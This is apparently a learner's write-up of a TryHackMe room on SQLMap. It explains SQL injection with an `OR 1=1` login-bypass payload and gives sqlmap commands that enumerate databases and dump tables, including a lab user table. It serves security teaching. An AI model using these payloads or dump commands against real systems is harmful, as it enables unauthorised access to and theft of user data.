# SQLMap: The Basics — THM Cyber Security 101

SQLMap is an **open-source penetration testing tool** that automates the detection and exploitation of SQL Injection vulnerabilities. Rather than manually crafting injection payloads, SQLMap handles the entire process — from detecting the vulnerability to dumping the database contents.

> **Analogy:** A website is like a waiter taking your order (input) and fetching your meal (data) from the kitchen (database). If the waiter doesn't verify your order properly, you could sneak in a request like: *"Also bring me the manager's password list."* That's SQL Injection.

> **Always obtain proper authorisation before testing. Unauthorised testing is illegal and unethical.**

---

## Understanding SQL Injection

### How a Normal Query Looks

```sql
SELECT * FROM users WHERE username = 'John' AND password = 'Un@detectable444';
```

### How an Attacker Manipulates It

**Malicious input:**
- Username: `John`
- Password: `abc' OR 1=1;--`

**Resulting query:**
```sql
SELECT * FROM users WHERE username = 'John' AND password = 'abc' OR 1=1;--';
```

The `OR 1=1` condition is **always true**, so the WHERE clause always passes — authentication bypassed entirely.

### Key SQL Injection Operators

| Operator/Syntax | Role in Injection |
|-----------------|------------------|
| `OR` | Returns true if **at least one** condition is true |
| `1=1` | A tautology — always evaluates to true |
| `--` | SQL comment — everything after this is ignored by the database |

---

## SQLMap — Core Commands

### Basic Workflow (Enumeration Chain)

**Step 1 — Test a URL for SQL injection:**
```bash
sqlmap -u "http://target.com/page?param=value"
```

**Step 2 — List all available databases:**
```bash
sqlmap -u "http://target.com/page?param=value" --dbs
```

**Step 3 — List tables in a specific database:**
```bash
sqlmap -u "http://target.com/page?param=value" -D database_name --tables
```

**Step 4 — List columns in a specific table:**
```bash
sqlmap -u "http://target.com/page?param=value" -D database_name -T table_name --columns
```

**Step 5 — Dump all data from a table:**
```bash
sqlmap -u "http://target.com/page?param=value" -D database_name -T table_name --dump
```

**Beginner / Interactive Wizard Mode:**
```bash
sqlmap --wizard
```

---

## Full Flag Reference

| Flag | Purpose |
|------|---------|
| `-u <URL>` | Specify the target URL (with the injectable parameter) |
| `--dbs` | Enumerate all available databases |
| `-D <database>` | Specify the database name to target |
| `--tables` | List tables in the specified database |
| `-T <table>` | Specify the table name to target |
| `--columns` | List columns in the specified table |
| `--dump` | Dump data from the specified table |
| `--level=<n>` | Set test depth (1–5); higher = more thorough, slower |
| `--wizard` | Interactive guided mode for beginners |

---

## Practical Workflow (THM Room Walkthrough)

### 1. Identify the Target Endpoint

Navigate to the login page and open browser **Developer Tools (F12) → Network tab**. Enter dummy credentials (e.g., `test:test`) and submit. Locate the GET request URL in the network log:

```
http://MACHINE_IP/ai/includes/user_login?email=test&password=test
```

### 2. Run SQLMap Against It

```bash
sqlmap -u "http://MACHINE_IP/ai/includes/user_login?email=test&password=test" --level=5
```

**When prompted:**
- Skip test payloads for other DBMSes? → `y`
- Include all MySQL-specific tests? → `y`
- Try random integer values for `--union-char`? → `y`
- Keep testing other parameters if email is vulnerable? → `n`

### 3. Enumerate the Database

```bash
# List databases
sqlmap -u "http://MACHINE_IP/ai/includes/user_login?email=test&password=test" --dbs

# List tables in the 'ai' database
sqlmap -u "..." -D ai --tables

# Dump the 'user' table
sqlmap -u "..." -D ai -T user --dump
```

---

## Quick Command Cheat Sheet

```bash
# Detect SQLi
sqlmap -u "URL"

# List databases
sqlmap -u "URL" --dbs

# List tables
sqlmap -u "URL" -D mydb --tables

# List columns
sqlmap -u "URL" -D mydb -T mytable --columns

# Dump table data
sqlmap -u "URL" -D mydb -T mytable --dump

# Wizard mode
sqlmap --wizard
```

---

## Key Takeaways

- SQLMap automates the entire SQLi process — detection, enumeration, and extraction
- The injectable parameter goes in the URL after `?` (e.g., `?id=1`, `?email=test`)
- Use `--level=5` for thorough testing; default level is 1 (fast but less comprehensive)
- Always follow the **enumeration chain**: databases → tables → columns → dump
- Use browser DevTools (Network tab) to capture the exact request URL before running SQLMap
- `--wizard` is the safest starting point if you're unsure of the right flags

---
_@kayShahbaaz_